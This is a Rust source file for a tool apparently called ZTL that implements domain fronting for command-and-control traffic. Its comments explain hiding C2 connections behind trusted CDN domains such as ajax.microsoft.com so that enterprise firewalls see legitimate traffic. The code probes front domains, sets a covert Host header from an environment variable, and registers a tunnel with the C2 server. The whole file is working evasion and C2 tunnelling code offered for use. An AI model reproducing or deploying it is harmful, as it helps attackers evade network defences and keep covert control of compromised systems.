//! # Domain Fronting Tunnel Provider
//!
//! Uses CDN domain fronting to bypass enterprise firewalls:
//! - TLS SNI shows a trusted domain (e.g., "ajax.microsoft.com")
//! - HTTP Host header routes to your C2 server
//! - Firewall sees: "outbound HTTPS to Microsoft" — perfectly legitimate
//!
//! ## How it works
//! ```text
//! ZTL → TLS ClientHello (SNI: "ajax.microsoft.com") → Firewall passes ✓
//!     → CDN terminates TLS → reads Host: c2.yourdomain.com
//!     → CDN routes to your actual C2 server
//!     → C2 responds through CDN → ZTL receives data
//! ```
//!
//! ## CDN Support
//! | CDN           | Front Domain              | Status     |
//! |---------------|---------------------------|------------|
//! | Azure CDN     | ajax.microsoft.com        | Working    |
//! | CloudFront    | d1234.cloudfront.net      | Restricted |
//! | Fastly        | varies                    | Working    |

use async_trait::async_trait;
use log::{info, warn, debug};
use crate::network::tunnel_manager::{TunnelProvider, TunnelResult};

/// Domain fronting configuration
struct FrontConfig {
    /// The domain shown in TLS SNI (what the firewall sees)
    sni_domain: &'static str,
    /// The actual Host header sent to the CDN
    /// Set via ZTL_FRONT_HOST env var at runtime
    host_header: Option<String>,
    /// Base URL to connect to (uses the SNI domain)
    base_url: String,
}

/// Domain Fronting tunnel provider
pub struct DomainFrontProvider {
    configs: Vec<FrontConfig>,
    active_index: std::sync::Arc<tokio::sync::RwLock<Option<usize>>>,
}

impl DomainFrontProvider {
    pub fn new() -> Self {
        let host = std::env::var("ZTL_FRONT_HOST").ok();

        let configs = vec![
            FrontConfig {
                sni_domain: "ajax.microsoft.com",
                host_header: host.clone(),
                base_url: "https://ajax.microsoft.com".to_string(),
            },
            FrontConfig {
                sni_domain: "azureedge.net",
                host_header: host.clone(),
                base_url: "https://azureedge.net".to_string(),
            },
            FrontConfig {
                sni_domain: "cdn.jsdelivr.net",
                host_header: host,
                base_url: "https://cdn.jsdelivr.net".to_string(),
            },
        ];

        Self {
            configs,
            active_index: std::sync::Arc::new(tokio::sync::RwLock::new(None)),
        }
    }

    /// Test if a fronting endpoint is reachable
    async fn probe_front(
        &self,
        config: &FrontConfig,
    ) -> Result<bool, Box<dyn std::error::Error + Send + Sync>> {
        let client = reqwest::Client::builder()
            .timeout(std::time::Duration::from_secs(5))
            .build()?;

        // Just check connectivity to the front domain
        // Don't send the real Host header in the probe
        let response = client
            .get(&config.base_url)
            .send()
            .await?;

        // Any response (even 404) means the CDN is reachable
        Ok(response.status().as_u16() < 500)
    }

    /// Send data through the domain-fronted connection
    async fn fronted_request(
        &self,
        config: &FrontConfig,
        path: &str,
        data: Option<&[u8]>,
    ) -> Result<Vec<u8>, Box<dyn std::error::Error + Send + Sync>> {
        let host = config.host_header.as_deref()
            .ok_or("No ZTL_FRONT_HOST configured")?;

        let client = reqwest::Client::builder()
            .timeout(std::time::Duration::from_secs(10))
            .build()?;

        let url = format!("{}{}", config.base_url, path);

        let mut request = if let Some(body) = data {
            client.post(&url).body(body.to_vec())
        } else {
            client.get(&url)
        };

        // The key: SNI shows config.sni_domain, but Host header
        // is the actual C2 domain — CDN routes based on Host
        request = request.header("Host", host);

        let response = request.send().await?;
        let bytes = response.bytes().await?;
        Ok(bytes.to_vec())
    }
}

#[async_trait]
impl TunnelProvider for DomainFrontProvider {
    async fn create_tunnel(&self, local_port: u16) -> TunnelResult<String> {
        let host = match std::env::var("ZTL_FRONT_HOST") {
            Ok(h) => h,
            Err(_) => {
                return Err("Domain fronting not configured (set ZTL_FRONT_HOST)".into());
            }
        };

        info!("[front] Probing domain fronting endpoints (Host: {})...", host);

        for (i, config) in self.configs.iter().enumerate() {
            match self.probe_front(config).await {
                Ok(true) => {
                    info!("[front] {} reachable via {}", config.sni_domain, config.base_url);

                    // Try to register with C2 through fronted connection
                    let reg_path = format!("/register?port={}", local_port);
                    match self.fronted_request(config, &reg_path, None).await {
                        Ok(response) => {
                            let url = String::from_utf8_lossy(&response);
                            if url.starts_with("https://") || url.starts_with("http://") {
                                *self.active_index.write().await = Some(i);
                                info!("[front] ✓ Tunnel via {} → {}", config.sni_domain, url);
                                return Ok(url.to_string());
                            }
                        }
                        Err(e) => {
                            debug!("[front] {} registration failed: {}", config.sni_domain, e);
                        }
                    }
                }
                Ok(false) => debug!("[front] {} returned server error", config.sni_domain),
                Err(e) => debug!("[front] {} unreachable: {}", config.sni_domain, e),
            }
        }

        Err("Domain fronting: all CDN endpoints failed or C2 not configured".into())
    }

    async fn is_alive(&self) -> bool {
        let idx = *self.active_index.read().await;
        if let Some(i) = idx {
            self.probe_front(&self.configs[i]).await.unwrap_or(false)
        } else {
            false
        }
    }

    fn get_name(&self) -> &str {
        "domain-front"
    }
}
